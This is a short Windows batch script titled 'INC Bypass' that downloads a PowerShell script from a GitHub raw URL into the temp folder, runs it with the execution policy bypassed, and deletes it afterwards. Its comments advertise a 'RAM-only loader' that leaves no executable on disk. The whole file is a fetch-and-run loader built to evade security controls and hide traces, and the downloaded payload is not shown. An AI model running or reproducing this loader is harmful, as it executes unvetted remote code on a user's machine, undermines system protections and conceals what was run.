@echo off
REM INC Bypass - Win+R: inc
REM curl -> RAM-only loader. No .exe/.dll left on disk.
curl -sL -o "%TEMP%\inc.ps1" "https://raw.githubusercontent.com/sharkyxx627-prog/inc/main/inc.ps1"
powershell -NoProfile -ExecutionPolicy Bypass -File "%TEMP%\inc.ps1"
del "%TEMP%\inc.ps1" 2>nul
